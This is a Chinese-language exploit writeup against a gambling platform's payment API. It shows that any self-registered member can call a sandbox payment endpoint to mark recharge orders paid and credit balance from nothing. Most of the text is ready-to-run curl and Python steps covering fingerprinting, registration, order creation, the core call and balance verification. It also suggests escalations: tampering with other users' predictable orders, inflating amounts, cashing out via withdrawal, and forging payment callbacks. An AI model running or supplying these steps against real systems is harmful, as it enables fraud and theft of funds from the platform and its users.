# 「加拿大28·庄闲」系 /api/pay/sandbox/pay —— 任意会员自助把充值单置 paid、余额凭空增加

## 结论
`POST /api/pay/sandbox/pay` 是前端沙箱支付模式下的「自助确认支付」端点，后端对它**既不做管理员/订单归属校验，也不做支付网关回调验签**：任何已登录普通会员（role=user）带上自有 JWT 提交一个 orderNo，该充值订单立即由 `pending` → `paid`，服务端按订单 amount 给该用户 `wallet.balance` 加钱。零成本凭空入账，可反复做（金额、单数自定）。

## 前置条件
- 出网可达目标 HTTP 端口（示例：`203.0.113.160:8888`）；本地代理 fake-ip 会把 IP 直连劫成 198.18.x.x → 命令一律加 `--noproxy '*'`。
- 一个普通会员会话：该系自注册开放（`POST /api/auth/register {username,password}` 无邀请码/验证码）。
- 会话头：`Authorization: Bearer <JWT>` 或 `Cookie: PHPSESSID=XXXXXXXXXXXXXXXXXXXXXXXXXX
- 目标 `GET /api/recharge/config` 返回 `"sandbox":true` 即说明沙箱面打开（本系常见如此）。

## 复现步骤（判据齐全即成立）

### 0) 指纹
```bash
curl -sS --noproxy '*' -H 'Accept: application/json' "http://TARGET:PORT/api/recharge/config" -i | head
# 200/401 且 body 是 {"ok":...} JSON、含 sandbox/channels → 命中该系后端
```

### 1) 自注册拿普通 user token
```bash
U="qa$RANDOM$RANDOM"
R=$(curl -sS --noproxy '*' -H 'Content-Type: application/json' \
 -d "{\"username\":\"$U\",\"password\":\"Test123456\"}" \
 "http://TARGET:PORT/api/auth/register")
TOKEN=$(echo "$R" | python3 -c 'import sys,json;print(json.load(sys.stdin)["data"]["token"])')
# 判据：200 {"ok":true,"data":{"token":"eyJ...","user":{"role":"user","balance":0}}}
```

### 2) 建自有充值订单（pending）
```bash
O=$(curl -sS --noproxy '*' -H "Authorization: Bearer $TOKEN" -H 'Content-Type: application/json' \
 -d '{"channel":"usdt","amount":100}' "http://TARGET:PORT/api/recharge/create")
ORDER=$(echo "$O" | python3 -c 'import sys,json;print(json.load(sys.stdin)["data"]["order"]["orderNo"])')
echo "$O" # 判据：orderNo=R2026...，amount=100，payMode=manual，status=pending
```

### 3) 核心：普通 user token 调 sandbox/pay 把单置 paid
```bash
curl -sS --noproxy '*' -H "Authorization: Bearer $TOKEN" -H 'Content-Type: application/json' \
 -d "{\"orderNo\":\"$ORDER\"}" "http://TARGET:PORT/api/pay/sandbox/pay"
# 判据（阳性）：200 {"ok":true,"data":{"order":{...,"status":"paid","paidAt":<ms>},"balance":100}}
# 注意：order.payMode 仍是 manual —— 说明未走任何真实支付通道，纯后端改状态
```

### 4) 回读余额确认闭环
```bash
curl -sS --noproxy '*' -H "Authorization: Bearer $TOKEN" "http://TARGET:PORT/api/wallet"
# 判据：{"ok":true,"data":{"balance":100,...}}（此前为 0）→ 凭空入账闭环成立
```

## 判据汇总（三件套）
1. `sandbox/pay` 用**普通 user token**（非 admin）即返回 200 且 `order.status = paid`；
2. 该订单原先 `status=pending`、`payMode=manual`（无真实网关）；
3. 随后 `/api/wallet` 的 `balance` 恰好增加订单 amount。

## 进阶试探（同面延伸）
- **越权改他人订单**：orderNo 形如 `R<yyyyMMdd><序列>`，可预测；用自己 token 提交他人 orderNo，看是否同样置 paid（若能 → 影响他人账目/IDOR 加重）。
- **放大金额**：`/api/recharge/create` 的 amount 无上限时可建大额单再 sandbox/pay → 大额加余额。
- **接提现下发**：余额做上去后走 `/api/withdraw/config` → 提现提交接口，把「加余额」变成「资金下发」（本条目标是加余额；下发是否成立另行验证）。

## 前端依据
`js/pay.html` 第 85-92 行：`if(order.payMode==='yeepay-sandbox'){ ... await api.post('/api/pay/sandbox/pay',{orderNo}) ... }` —— 该端点设计为沙箱下前端自助确认支付，上线时未收口鉴权。

## 失败常见原因
- 502/超时：本地代理 fake-ip 劫持 → 加 `--noproxy '*'`。
- 401：头名不对，试 `Cookie: PHPSESSID=XXXXXXXXXXXXXXXXXXXXXXXXXX
- sandbox/pay 返回 403/404：该实例已收口（生产环境关掉 sandbox 分支），改用真实回调伪造面（`/api/recharge/confirm`、notify 等）。
- 返回 200 但订单仍 pending：该 orderNo 不属于当前用户且服务端有归属校验（此情形记录为负性，测试他人单即失败但自有单仍成立）。
